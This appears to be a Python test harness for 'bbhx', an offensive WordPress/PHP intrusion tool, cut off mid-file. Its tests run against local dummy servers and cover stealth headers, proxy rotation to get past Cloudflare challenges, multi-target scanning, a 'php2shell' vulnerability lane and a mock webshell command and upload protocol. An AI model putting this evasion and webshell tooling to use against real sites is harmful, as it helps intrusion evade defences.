#!/usr/bin/env python3
"""bbhx hybrid regression test harness (stdlib-only, lintas OS).

Ngikutin cakupan yang dulu dites manual pakai PowerShell (run_proxy_test.ps1):
  - selftest teks + JSON (79 cek)
  - doctor (Python + engine PHP)
  - CLI pass-through Python -> PHP (JSON sama dengan php bbhx.php)
  - JSON exit awal (cmd tanpa --cmd, tanpa URL, lane error, proxy invalid)
  - dummy site + logging proxy (built-in Python, tanpa PHP server):
      A. --proxy
      B. --stealth --proxy
      C. --rotate-ua --delay 100 langsung
      D. proxy mati -> JSON ok=false + exit 1
      E. proxy pool (--proxies) rotasi round-robin + WAF adaptive (Cloudflare 403 -> retry + pindah proxy)
  - menu interaktif Python via pipe (banner sekali, opsi lanjutan proxy/stealth/timeout/ua)
  - swarm (multi-target, proxy pool, retry, resume, auto-lane)
  - post-exploit action (harvest/privesc/pivot/persist/cleanup/wipe) via php -S + payload shell v4
  - auto mode (default aman, --auto-full/--auto-cleanup/--auto-wipe, fallback cross-lane wp <-> php2shell)
  - tty Python (dummy shell handler: verify, --cmd, pipe cd/upload/download, state file, history)

Pakai:
    python tools/hybrid_regression.py
"""

from __future__ import annotations

import base64
import http.client
import json
import os
import re
import shlex
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BBHX_PY = os.path.join(ROOT, "bbhx.py")
BBHX_PHP = os.path.join(ROOT, "bbhx.php")

RESULTS: list[tuple[str, bool, str]] = []


def check(name: str, cond: Any, detail: str = "") -> None:
    ok = bool(cond)
    RESULTS.append((name, ok, detail))
    print(("[PASS] " if ok else "[FAIL] ") + name + ((" - " + detail) if detail else ""))
    sys.stdout.flush()


def find_php() -> str | None:
    return os.environ.get("BBHX_PHP") or shutil.which("php")


def _decode(v: Any) -> str:
    if v is None:
        return ""
    if isinstance(v, bytes):
        return v.decode("utf-8", errors="replace")
    return str(v)


def run_cli(args: list[str], input_text: str | None = None, timeout: int = 120,
            env: dict[str, str] | None = None) -> tuple[int, str, str, float]:
    e = os.environ.copy()
    if env:
        e.update(env)
    t0 = time.time()
    try:
        inp = input_text.encode("utf-8") if input_text is not None else None
        cp = subprocess.run([sys.executable, BBHX_PY] + args, input=inp, cwd=ROOT,
                            capture_output=True, timeout=timeout, env=e)
        return cp.returncode, _decode(cp.stdout), _decode(cp.stderr), (time.time() - t0) * 1000.0
    except subprocess.TimeoutExpired as ex:
        return 124, _decode(ex.stdout), _decode(ex.stderr) + "\nTIMEOUT", (time.time() - t0) * 1000.0


def parse_json(out: str) -> dict | None:
    try:
        j = json.loads(out)
        return j if isinstance(j, dict) else None
    except Exception:
        return None


# ------------------------------------------------------------------ dummy servers
class _Server(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


class _SiteHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a: Any) -> None:
        pass

    def _respond(self) -> None:
        length = int(self.headers.get("Content-Length") or 0)
        if length > 0:
            self.rfile.read(length)
        srv = self.server
        with srv.log_lock:  # type: ignore[attr-defined]
            wf = int(getattr(srv, "waf_first", 0))
            hit = wf > 0
            if hit:
                srv.waf_first = wf - 1  # type: ignore[attr-defined]
        if hit:
            # simulasi challenge Cloudflare: 403 + title Just a moment + cf-ray
            body = (b"<!doctype html><html><head><title>Just a moment...</title></head>"
                    b"<body><noscript>Enable JavaScript and cookies to continue</noscript></body></html>")
            self.send_response(403)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Server", "cloudflare")
            self.send_header("CF-RAY", "8a1-SIN")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
            with srv.log_lock:  # type: ignore[attr-defined]
                srv.log.append({"method": self.command, "path": self.path, "ua": self.headers.get("User-Agent", ""),
                                "t": time.time(), "waf": True})  # type: ignore[attr-defined]
            return
        body = (b"<!doctype html><html><head><title>Dummy Site</title></head>"
                b"<body>hello from dummy site</body></html>")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Server", "DummySite/1.0")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)
        with srv.log_lock:  # type: ignore[attr-defined]
            srv.log.append({"method": self.command, "path": self.path,  # type: ignore[attr-defined]
                            "ua": self.headers.get("User-Agent", ""), "t": time.time()})

    do_GET = do_POST = do_HEAD = _respond


class _PhpApacheHandler(_SiteHandler):
    """Dummy non-WP yang ngaku Apache 2.4.69 + PHP 8.4.26 (buat tes lane php2shell)."""

    def _respond(self) -> None:
        length = int(self.headers.get("Content-Length") or 0)
        if length > 0:
            self.rfile.read(length)
        body = b"<html><body>php app dummy</body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Server", "Apache/2.4.69 (Debian)")
        self.send_header("X-Powered-By", "PHP/8.4.26")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    do_GET = do_POST = do_HEAD = _respond


class _ProxyHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a: Any) -> None:
        pass

    def _handle(self) -> None:
        srv = self.server
        if not self.path.lower().startswith("http://"):
            self.send_error(400, "proxy expects absolute URI")
            return
        u = urllib.parse.urlsplit(self.path)
        host = u.hostname or ""
        port = u.port or 80
        path = urllib.parse.urlunsplit(("", "", u.path or "/", u.query, ""))
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length > 0 else b""
        entry = {
            "method": self.command,
            "url": self.path,
            "ua": self.headers.get("User-Agent", ""),
            "accept_language": self.headers.get("Accept-Language", ""),
            "accept": self.headers.get("Accept", ""),
            "upgrade_insecure": self.headers.get("Upgrade-Insecure-Requests", ""),
            "t": time.time(),
        }
        with srv.log_lock:  # type: ignore[attr-defined]
            srv.log.append(entry)  # type: ignore[attr-defined]

        fwd: dict[str, str] = {}
        for k, v in self.headers.items():
            if k.lower() in ("proxy-connection", "connection", "keep-alive",
                             "transfer-encoding", "te", "upgrade"):
                continue
            fwd[k] = v
        fwd["Connection"] = "close"
        try:
            conn = http.client.HTTPConnection(host, port, timeout=10)
            conn.request(self.command, path, body=body if body else None, headers=fwd)
            resp = conn.getresponse()
            data = resp.read()
            status, reason, hdrs = resp.status, resp.reason, resp.getheaders()
            conn.close()
        except Exception as ex:
            data = str(ex).encode("utf-8", errors="replace")
            status, reason, hdrs = 502, "Bad Gateway", [("Content-Type", "text/plain")]
        self.send_response(status, reason)
        skip = {"transfer-encoding", "connection", "keep-alive", "content-length"}
        for k, v in hdrs:
            if k.lower() in skip:
                continue
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(data)

    do_GET = do_POST = do_HEAD = _handle


class _ShellHandler(BaseHTTPRequestHandler):
    """Dummy shell v4 (buat tes tty Python): verify php, cmd, upload multipart, download."""
    protocol_version = "HTTP/1.1"

    def log_message(self, *a: Any) -> None:
        pass

    def _send(self, code: int, body: bytes, ctype: str = "text/plain; charset=utf-8") -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _do(self) -> None:
        u = urllib.parse.urlsplit(self.path)
        q = urllib.parse.parse_qs(u.query, keep_blank_values=True)
        act = (q.get("bbhx") or [""])[0]
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length > 0 else b""
        srv = self.server
        with srv.log_lock:  # type: ignore[attr-defined]
            srv.log.append({"method": self.command, "path": self.path, "act": act, "t": time.time()})  # type: ignore[attr-defined]
        if act == "php":
            raw = (q.get("c") or [""])[0]
            try:
                code = base64.b64decode(raw).decode("utf-8", errors="replace")
            except Exception:
                code = ""
            m = re.search(r"echo '([A-Za-z0-9_]+)'", code)
            self._send(200, (m.group(1) if m else "").encode("utf-8"))
            return
        if act == "cmd":
            c = (q.get("c") or [""])[0]
            cwd = (q.get("cwd") or [""])[0] or "/home/tty"
            cs = c.strip()
            if cs in ("pwd", "cd"):
                out = cwd + "\n"
            elif cs.startswith("cd ") and "&&" in cs:
                try:
                    parts = shlex.split(cs)
                    cwd = parts[1]
                except Exception:
                    pass
                out = cwd + "\n"
            elif cs.startswith("echo "):
                out = cs[len("echo "):] + "\n"
            else:
                out = "ran:" + c + "\n"
            self._send(200, out.encode("utf-8"))
            return
        if act == "download":
            f = (q.get("f") or [""])[0]
            if not f:
                self._send(404, b"not found")
                return
            self._send(200, b"REMOTE-BYTES:" + f.encode("utf-8"))
            return
        if act == "upload":
            head = body[:800].decode("latin-1", errors="replace")
            m = re.search(r'filename="([^"]*)"', head)
            name = m.group(1) if m else ""
            he = body.find(b"\r\n\r\n")
            ts = body.rfind(b"\r\n--")
            data = body[he + 4:ts] if (he >= 0 and ts > he) else b""
            d = (q.get("d") or [""])[0] or "/"
            with srv.log_lock:  # type: ignore[attr-defined]
                srv.uploads.append({"dir": d, "name": name, "size": len(data)})  # type: ignore[attr-defined]
            j = json.dumps({"ok": True, "path": d.rstrip("/") + "/" + name, "size": len(data)})
            self._send(200, j.encode("utf-8"), "application/json")
            return
        self._send(200, b"ok")

    do_GET = do_POST = _do


def _start_server(handler: type[BaseHTTPRequestHandler]) -> tuple[_Server, int]:
    srv = _Server(("127.0.0.1", 0), handler)
    srv.log = []  # type: ignore[attr-defined]
    srv.log_lock = threading.Lock()  # type: ignore[attr-defined]
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, port


def _log_slice(srv: _Server, since: int) -> list[dict[str, Any]]:
    with srv.log_lock:  # type: ignore[attr-defined]
        return list(srv.log[since:])  # type: ignore[attr-defined]


def _log_len(srv: _Server) -> int:
    with srv.log_lock:  # type: ignore[attr-defined]
        return len(srv.log)  # type: ignore[attr-defined]


def free_port() -> int:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


# ------------------------------------------------------------------ tests
def main() -> int:
    site, site_port = _start_server(_SiteHandler)
    proxy, proxy_port = _start_server(_ProxyHandler)
    proxy2, proxy2_port = _start_server(_ProxyHandler)
    php_srv, php_port = _start_server(_PhpApacheHandler)
    waf_srv, waf_port = _start_server(_SiteHandler)
    waf_srv.waf_first = 0  # type: ignore[attr-defined]
    shell_srv, shell_port = _start_server(_ShellHandler)
    shell_srv.uploads = []  # type: ignore[attr-defined]
    site_url = f"http://127.0.0.1:{site_port}"
    php_url = f"http://127.0.0.1:{php_port}"
    proxy_host = f"127.0.0.1:{proxy_port}"
    proxy_url = f"http://{proxy_host}"
    proxy2_host = f"127.0.0.1:{proxy2_port}"
    proxy2_url = f"http://{proxy2_host}"
    waf_url = f"http://127.0.0.1:{waf_port}"
    shell_base = f"http://127.0.0.1:{shell_port}"
    shell_url = shell_base + "/shell.php"
    print(f"site={site_url} php={php_url} proxy={proxy_url} proxy2={proxy2_url} shell={shell_base}")
    print("=" * 72)
    swarm_tmp = tempfile.mkdtemp(prefix="bbhx_swarm_")
    php_srv_proc: subprocess.Popen[bytes] | None = None
    post_tmp = tempfile.mkdtemp(prefix="bbhx_post_")
    gf_tmp = tempfile.mkdtemp(prefix="bbhx_gf_")
    gf_proc: subprocess.Popen[bytes] | None = None
    state_file_cleanup: list[str] = []
    try:
        # ---- 1. selftest teks
        rc, out, err, ms = run_cli(["selftest", "--no-color"], timeout=180)
        plus, minus = out.count("[+]"), out.count("[-]")
        check("selftest teks 88 hijau", rc == 0 and plus == 88 and minus == 0,
              f"exit={rc} plus={plus} minus={minus} {int(ms)}ms")

        # ---- 2. selftest JSON
        rc, out, err, ms = run_cli(["selftest", "--json"], timeout=180)
        j = parse_json(out)
        st = (j or {}).get("selftest") or {}
        check("selftest --json ok=true total=88 failed=0",
              rc == 0 and j is not None and j.get("ok") is True
              and st.get("total") == 88 and st.get("failed") == 0,
              f"exit={rc} ok={(j or {}).get('ok')} total={st.get('total')} failed={st.get('failed')}")

        # ---- 3. doctor
        rc, out, err, ms = run_cli(["doctor", "--no-color"], timeout=30)
        check("doctor teks", rc == 0 and "SIAP" in out and "Python" in out and "PHP" in out,
              f"exit={rc} {int(ms)}ms")
        rc, out, err, ms = run_cli(["doctor", "--json"], timeout=30)
        j = parse_json(out)
        check("doctor --json", rc == 0 and j is not None and j.get("ok") is True
              and bool((j or {}).get("php", {}).get("version")),
              f"exit={rc} php={(j or {}).get('php', {}).get('version')}")

        # ---- 4. CLI pass-through JSON sama dengan PHP
        php = find_php()
        args = ["wp", "-u", "http://127.0.0.1:9", "stack", "--json", "--timeout", "5"]
        rc_py, out_py, _, _ = run_cli(args, timeout=60)
        jpy = parse_json(out_py)
        if php:
            try:
                cp = subprocess.run([php, BBHX_PHP] + args, cwd=ROOT, capture_output=True, timeout=60)
                rc_php = cp.returncode
                jphp = parse_json(_decode(cp.stdout))
            except Exception as ex:
                rc_php, jphp = -1, None
                err = str(ex)
        else:
            rc_php, jphp = -1, None
        same = (jpy is not None and jphp is not None and set(jpy.keys()) == set(jphp.keys())
                and jpy.get("action") == jphp.get("action") == "stack"
                and jpy.get("lane") == jphp.get("lane") == "wp"
                and jpy.get("ok") is False and jphp.get("ok") is False)
        check("CLI pass-through JSON sama dengan php bbhx.php",
              rc_py == rc_php == 1 and same,
              f"exit py={rc_py} php={rc_php} keys py={len(jpy or {})} php={len(jphp or {})}")

        # ---- 5. JSON exit awal
        early = [
            ("JSON exit awal: cmd tanpa --cmd", ["wp", "-u", site_url, "cmd", "--json", "--timeout", "5"], "--cmd"),
            ("JSON exit awal: tanpa URL", ["wp", "--json"], "url wajib"),
            ("JSON exit awal: lane error", ["wp", "php2shell", "--json"], "lane"),
            ("JSON exit awal: proxy invalid", ["wp", "-u", site_url, "stack", "--proxy", "bukan-proxy", "--json"], "proxy tidak valid"),
        ]
        for name, eargs, needle in early:
            rc, out, _, _ = run_cli(eargs, timeout=30)
            j = parse_json(out)
            okk = j is not None and rc == 1 and j.get("ok") is False and needle in (j.get("error") or "")
            check(name, okk, f"exit={rc} ok={(j or {}).get('ok')} error={(j or {}).get('error')}")

        # ---- 6A. proxy tanpa stealth
        s0 = _log_len(proxy)
        rc, out, _, ms = run_cli(["wp", "-u", site_url, "stack", "--proxy", proxy_host,
                                  "--json", "--timeout", "10"], timeout=60)
        j = parse_json(out)
        ea = _log_slice(proxy, s0)
        a_ok = (rc == 0 and j is not None and j.get("ok") is True and j.get("home_code") == 200
                and j.get("http", {}).get("proxy") == proxy_url
                and len(ea) >= 3 and all(e["ua"] for e in ea)
                and all(e["url"].startswith(site_url) for e in ea))
        check("A --proxy: semua request lewat proxy, UA gak kosong", a_ok,
              f"exit={rc} req={len(ea)} ok={(j or {}).get('ok')} home_code={(j or {}).get('home_code')} proxy={(j or {}).get('http', {}).get('proxy')}")

        # ---- 6B. stealth via proxy
        s0 = _log_len(proxy)
        rc, out, _, ms = run_cli(["wp", "-u", site_url, "stack", "--proxy", proxy_url, "--stealth",
                                  "--json", "--timeout", "10"], timeout=60)
        j = parse_json(out)
        eb = _log_slice(proxy, s0)
        hcfg = (j or {}).get("http", {})
        uas = sorted({e["ua"] for e in eb if e["ua"]})
        lang_ok = all(e["accept_language"].startswith("en-US") for e in eb) and len(eb) > 0
        acc_ok = all("text/html" in e["accept"] for e in eb)
        upg_ok = all(e["upgrade_insecure"] == "1" for e in eb)
        elapsed = int((j or {}).get("elapsed_ms") or 0)
        b_ok = (rc == 0 and j is not None and j.get("ok") is True and len(eb) >= 3
                and hcfg.get("delay_ms") == 60 and hcfg.get("jitter_ms") == 300
                and hcfg.get("rotate_ua") is True and hcfg.get("headers") is True
                and lang_ok and acc_ok and upg_ok and len(uas) >= 2 and elapsed >= int(0.5 * len(eb) * 60))
        check("B --stealth --proxy: header browser + UA rotasi + delay/jitter", b_ok,
              f"exit={rc} req={len(eb)} uas={len(uas)} lang={lang_ok} accept={acc_ok} upgrade={upg_ok} elapsed_ms={elapsed}")

        # ---- 6C. rotate-ua + delay langsung (tanpa proxy)
        site0 = _log_len(site)
        sw = time.time()
        rc, out, _, _ = run_cli(["wp", "-u", site_url, "stack", "--rotate-ua", "--delay", "100",
                                 "--jitter", "0", "--json", "--timeout", "10"], timeout=60)
        wall_ms = (time.time() - sw) * 1000.0
        j = parse_json(out)
        ec = _log_slice(site, site0)
        hcfg = (j or {}).get("http", {})
        min_ms = 0.7 * len(ec) * 100 if ec else 0
        c_ok = (rc == 0 and j is not None and j.get("ok") is True
                and hcfg.get("delay_ms") == 100 and hcfg.get("jitter_ms") == 0
                and hcfg.get("rotate_ua") is True
                and len(ec) >= 3 and wall_ms >= min_ms and int((j or {}).get("elapsed_ms") or 0) >= min_ms)
        check("C --rotate-ua --delay 100 (langsung): waktu nambah sesuai delay", c_ok,
              f"exit={rc} req={len(ec)} wall_ms={int(wall_ms)} elapsed_ms={(j or {}).get('elapsed_ms')} min_ms={int(min_ms)}")

        # ---- 6D. proxy mati
        dead = free_port()
        rc, out, _, _ = run_cli(["wp", "-u", site_url, "stack", "--proxy", f"127.0.0.1:{dead}",
                                 "--json", "--timeout", "5"], timeout=45)
        j = parse_json(out)
        err = (j or {}).get("error") or ""
        d_ok = (rc == 1 and j is not None and j.get("ok") is False
                and "target tidak bisa dihubungi" in err
                and j.get("http", {}).get("proxy") == f"http://127.0.0.1:{dead}")
        check("D proxy mati: JSON ok=false + exit 1 + error jelas", d_ok,
              f"exit={rc} ok={(j or {}).get('ok')} error={err[:120]}")

        # ---- 6E. proxy pool (--proxies): rotasi round-robin antar 2 proxy + statistik http.waf
        pool_f = os.path.join(swarm_tmp, "engine_proxies.txt")
        with open(pool_f, "w", encoding="utf-8") as fh:
            fh.write("# pool engine\n" + proxy_host + "\n" + proxy2_host + "\n")
        p1_0, p2_0 = _log_len(proxy), _log_len(proxy2)
        rc, out, _, _ = run_cli(["wp", "-u", site_url, "stack", "--proxies", pool_f,
                                 "--json", "--timeout", "10"], timeout=60)
        j = parse_json(out) or {}
        ep1, ep2 = _log_slice(proxy, p1_0), _log_slice(proxy2, p2_0)
        hcfg = j.get("http", {})
        wafj = hcfg.get("waf", {})
        pool_ok = (rc == 0 and j.get("ok") is True and j.get("home_code") == 200
                   and hcfg.get("proxy_pool") == 2
                   and hcfg.get("proxies") == [proxy_url, proxy2_url]
                   and len(ep1) >= 1 and len(ep2) >= 1 and abs(len(ep1) - len(ep2)) <= 1
                   and wafj.get("requests") == len(ep1) + len(ep2) and wafj.get("events") == 0
                   and wafj.get("proxies", {}).get(proxy_url, {}).get("ok", 0) == len(ep1)
                   and wafj.get("proxies", {}).get(proxy2_url, {}).get("ok", 0) == len(ep2))
        check("E1 --proxies: rotasi round-robin 2 proxy + statistik http.waf per proxy", pool_ok,
              f"exit={rc} p1={len(ep1)} p2={len(ep2)} pool={hcfg.get('proxy_pool')} waf={wafj.get('events')}")

        # ---- 6F. WAF adaptive: request pertama kena challenge Cloudflare -> retry + pindah proxy -> sukses
        waf_srv.waf_first = 1  # type: ignore[attr-defined]
        p1_0, p2_0 = _log_len(proxy), _log_len(proxy2)
        rc, out, _, _ = run_cli(["wp", "-u", waf_url, "stack", "--proxies", pool_f,
                                 "--waf-retries", "2", "--waf-backoff", "30", "--proxy-cooldown", "5",
                                 "--json", "--timeout", "10"], timeout=60)
        j = parse_json(out) or {}
        hcfg = j.get("http", {})
        wafj = hcfg.get("waf", {})
        ew1, ew2 = _log_slice(proxy, p1_0), _log_slice(proxy2, p2_0)
        waf_ok = (rc == 0 and j.get("ok") is True and j.get("home_code") == 200
                  and wafj.get("events", 0) >= 1 and wafj.get("kinds", {}).get("cloudflare", 0) >= 1
                  and wafj.get("retries", 0) >= 1
                  and wafj.get("proxies", {}).get(proxy_url, {}).get("waf", 0) >= 1
                  and wafj.get("proxies", {}).get(proxy2_url, {}).get("ok", 0) >= 1
                  and len(ew1) >= 1 and len(ew2) >= 1
                  and waf_srv.waf_first == 0)  # type: ignore[attr-defined]
        check("E2 WAF adaptive: Cloudflare 403 -> backoff + retry + rotasi proxy -> home_code 200", waf_ok,
              f"exit={rc} ok={j.get('ok')} home_code={j.get('home_code')} events={wafj.get('events')} "
              f"kinds={wafj.get('kinds')} retries={wafj.get('retries')} p1={len(ew1)} p2={len(ew2)}")

        # ---- 7. menu interaktif Python (pipe)
        rc, out, err, ms = run_cli(["--no-color"], input_text=f"1\n{site_url}\nstack\n\n\n\n\n", timeout=60)
        banner_n = out.count("W O R D P R E S S")
        ansi_present = "\033[" in out
        m1_ok = (rc == 0 and banner_n == 1 and "PILIH LANE" in out and "OPSI LANJUTAN" in out
                 and "ACTION stack" in out and "LANE" in out and not ansi_present)
        check("menu Python: banner sekali, pilih WP/URL/stack, opsi lanjutan default", m1_ok,
              f"exit={rc} banner={banner_n} ansi={ansi_present}")

        # menu + opsi lanjutan: proxy + stealth + timeout + UA custom
        s0 = _log_len(proxy)
        inp = f"1\n{site_url}\nstack\n{proxy_host}\ny\n10\nBBHX-MenuUA/1.0\n"
        rc, out, err, ms = run_cli(["--no-color"], input_text=inp, timeout=60)
        em = _log_slice(proxy, s0)
        net_ok = ("NET proxy " + proxy_url) in out or ("NET proxy " + proxy_host) in out
        m2_ok = (rc == 0 and net_ok and "delay 60ms" in out and "jitter 300ms" in out
                 and "rotate-ua" in out and "browser-headers" in out
                 and len(em) >= 3 and all(e["ua"] == "BBHX-MenuUA/1.0" for e in em)
                 and all(e["accept_language"].startswith("en-US") for e in em))
        check("menu Python: opsi lanjutan proxy+stealth+timeout+UA diterusin ke PHP", m2_ok,
              f"exit={rc} req={len(em)} net={net_ok} ua_ok={all(e['ua'] == 'BBHX-MenuUA/1.0' for e in em)}")

        # mapping opts_to_argv unit (timeout ikut masuk)
        code = ("import bbhx; print('|'.join(bbhx.opts_to_argv({'lane':'wp','url':'http://x','action':'stack',"
                "'proxy':'p','stealth':True,'timeout':7,'ua':'U'})))")
        cp = subprocess.run([sys.executable, "-c", code], cwd=ROOT, capture_output=True, timeout=20)
        got = _decode(cp.stdout).strip()
        want = "wp|-u|http://x|stack|--proxy|p|--stealth|--timeout|7|--ua|U"
        check("opts_to_argv: --proxy/--stealth/--timeout/--ua terpetakan", got == want,
              f"got={got}")

        code = ("import bbhx; print('|'.join(bbhx.opts_to_argv({'lane':'wp','url':'http://x','action':'auto',"
                "'auto_full':True,'auto_cleanup':True,'auto_wipe':True,'no_fallback':True,'dry_run':True,"
                "'shell_url':'http://x/s.php'})))")
        cp = subprocess.run([sys.executable, "-c", code], cwd=ROOT, capture_output=True, timeout=20)
        got2 = _decode(cp.stdout).strip()
        want2 = ("wp|-u|http://x|auto|--dry-run|--auto-full|--auto-cleanup|--auto-wipe|--no-fallback"
                 "|--shell-url|http://x/s.php")
        check("opts_to_argv: --auto-full/--auto-cleanup/--auto-wipe/--no-fallback/--dry-run/--shell-url terpetakan",
              got2 == want2, f"got={got2}")

        # ---- 8. swarm (multi-target paralel, proxy pool, retry, resume, auto-lane)
        sys.path.insert(0, ROOT)
        from bbhxlib import swarm as swarm_mod  # noqa: E402

        rc, out, err, ms = run_cli(["swarm", "--help"], timeout=30)
        check("swarm --help", rc == 0 and "bbhx swarm" in out and "--jsonl" in out and "--resume" in out,
              f"exit={rc}")

        rc, out, err, ms = run_cli(["swarm", "--no-color"], timeout=30)
        check("swarm tanpa target: exit 1 + pesan jelas", rc == 1 and "gak ada target" in err,
              f"exit={rc} err={err.strip()[:100]}")

        # 8a. auto-lane murni: stack JSON non-WP -> wp; PHP 8.4.26 + Apache -> php2shell
        rc, out, _, _ = run_cli(["wp", "-u", site_url, "stack", "--json", "--timeout", "10"], timeout=60)
        j_site = parse_json(out) or {}
        lane_site, info_site = swarm_mod.swarm_choose_lane(j_site)
        rc2, out2, _, _ = run_cli(["wp", "-u", php_url, "stack", "--json", "--timeout", "10"], timeout=60)
        j_php = parse_json(out2) or {}
        lane_php, info_php = swarm_mod.swarm_choose_lane(j_php)
        choose_ok = (lane_site == "wp" and info_site.get("is_wp") is False
                     and lane_php == "php2shell" and info_php.get("php2shell_vuln") is True
                     and info_php.get("server") == "apache" and info_php.get("php_version") == "8.4.26")
        check("swarm choose lane: non-WP->wp, PHP 8.4.26+Apache->php2shell", choose_ok,
              f"site={lane_site}/{info_site} php={lane_php}/{info_php}")

        # 8b. swarm nyata (dedupe target, JSONL, ringkasan)
        jl1 = os.path.join(swarm_tmp, "satu.jsonl")
        rc, out, err, ms = run_cli(["swarm", "-u", site_url, "-u", site_url + "/", "-a", "stack",
                                    "--workers", "2", "--jsonl", jl1, "--timeout", "10", "--no-color"], timeout=120)
        rows1 = []
        if os.path.isfile(jl1):
            with open(jl1, "r", encoding="utf-8") as fh:
                rows1 = [json.loads(x) for x in fh if x.strip()]
        r0 = rows1[0] if rows1 else {}
        s_ok = (rc == 0 and len(rows1) == 1 and r0.get("target") == site_url and r0.get("ok") is True
                and r0.get("lane") == "wp" and r0.get("action") == "stack"
                and isinstance(r0.get("engine"), dict) and r0["engine"].get("ok") is True
                and r0["engine"].get("home_code") == 200 and r0.get("proxy") is None
                and "SWARM SELESAI" in out and "diproses=1 ok=1" in out
                and not (r0.get("attempts") or 0) > 1)
        check("swarm: dedupe target, engine --json, JSONL + ringkasan", s_ok,
              f"exit={rc} rows={len(rows1)} ok={r0.get('ok')} target={r0.get('target')} {int(ms)}ms")

        # 8c. proxy pool: 2 target, 2 proxy, workers=1 -> rotasi per target
        targets_f = os.path.join(swarm_tmp, "targets.txt")
        proxies_f = os.path.join(swarm_tmp, "proxies.txt")
        with open(targets_f, "w", encoding="utf-8") as fh:
            fh.write("# target swarm\n" + site_url + "\n" + f"http://localhost:{site_port}\n")
        with open(proxies_f, "w", encoding="utf-8") as fh:
            fh.write("# proxy pool\n" + proxy_host + "\n" + proxy2_host + "\n")
        p1_0, p2_0 = _log_len(proxy), _log_len(proxy2)
        jl2 = os.path.join(swarm_tmp, "pool.jsonl")
        rc, out, err, ms = run_cli(["swarm", "-f", targets_f, "-a", "stack", "--proxies", proxies_f,
                                    "--workers", "1", "--jsonl", jl2, "--timeout", "10", "--no-color"], timeout=120)
        rows2 = []
        if os.path.isfile(jl2):
            with open(jl2, "r", encoding="utf-8") as fh:
                rows2 = [json.loads(x) for x in fh if x.strip()]
        used = {r.get("proxy") for r in rows2}
        e1, e2 = _log_slice(proxy, p1_0), _log_slice(proxy2, p2_0)
        pool_ok = (rc == 0 and len(rows2) == 2 and all(r.get("ok") for r in rows2)
                   and used == {proxy_url, proxy2_url} and len(e1) >= 3 and len(e2) >= 3
                   and f"proxy  {proxy_url} -> ok=1 gagal=0" in out
                   and f"proxy  {proxy2_url} -> ok=1 gagal=0" in out)
        check("swarm proxy pool: 2 target rotasi ke 2 proxy + rekap proxy", pool_ok,
              f"exit={rc} rows={len(rows2)} used={sorted(used)} proxy1={len(e1)} proxy2={len(e2)}")

        # 8d. retry + rotasi proxy: attempt 1 proxy mati -> attempt 2 proxy hidup sukses
        dead = free_port()
        dead_url = f"http://127.0.0.1:{dead}"
        proxies_bad_f = os.path.join(swarm_tmp, "proxies_bad.txt")
        with open(proxies_bad_f, "w", encoding="utf-8") as fh:
            fh.write(f"127.0.0.1:{dead}\n{proxy_host}\n")
        jl3 = os.path.join(swarm_tmp, "retry.jsonl")
        rc, out, err, ms = run_cli(["swarm", "-u", site_url, "-a", "stack", "--proxies", proxies_bad_f,
                                    "--retries", "2", "--workers", "1", "--jsonl", jl3,
                                    "--timeout", "5", "--no-color"], timeout=120)
        rows3 = []
        if os.path.isfile(jl3):
            with open(jl3, "r", encoding="utf-8") as fh:
                rows3 = [json.loads(x) for x in fh if x.strip()]
        r3 = rows3[0] if rows3 else {}
        hist = r3.get("attempt_history") or []
        retry_ok = (rc == 0 and len(rows3) == 1 and r3.get("ok") is True and r3.get("attempts") == 2
                    and r3.get("proxy") == proxy_url and len(hist) == 2
                    and hist[0].get("ok") is False and hist[0].get("proxy") == dead_url
                    and hist[1].get("ok") is True and hist[1].get("proxy") == proxy_url
                    and f"proxy  {dead_url} -> ok=0 gagal=1" in out)
        check("swarm retry: proxy mati attempt 1 -> rotasi proxy attempt 2 sukses", retry_ok,
              f"exit={rc} attempts={r3.get('attempts')} proxy={r3.get('proxy')} hist={[ (h.get('proxy'), h.get('ok')) for h in hist ]}")

        # 8e. resume: skip target yang sudah sukses; yang gagal tetap dicoba (unit)
        rc, out, err, ms = run_cli(["swarm", "-f", targets_f, "-a", "stack", "--proxies", proxies_f,
                                    "--workers", "1", "--jsonl", jl2, "--resume", "--timeout", "10",
                                    "--no-color"], timeout=60)
        rows2b = []
        if os.path.isfile(jl2):
            with open(jl2, "r", encoding="utf-8") as fh:
                rows2b = [json.loads(x) for x in fh if x.strip()]
        res_ok = (rc == 0 and "resume: skip 2 target" in out and "diproses=0" in out
                  and len(rows2b) == 2)
        mix_f = os.path.join(swarm_tmp, "mix.jsonl")
        with open(mix_f, "w", encoding="utf-8") as fh:
            fh.write(json.dumps({"target": "http://a", "ok": True}) + "\n")
            fh.write(json.dumps({"target": "http://b", "ok": False}) + "\n")
            fh.write("not json\n")
        done_set = swarm_mod._load_done_targets(mix_f)
        res_ok = res_ok and done_set == {"http://a"}
        check("swarm --resume: skip yang ok, yang gagal/rusak gak di-skip", res_ok,
              f"exit={rc} rows={len(rows2b)} done={sorted(done_set)}")

        # 8f. extract findings + proxy stats unit
        syn = [
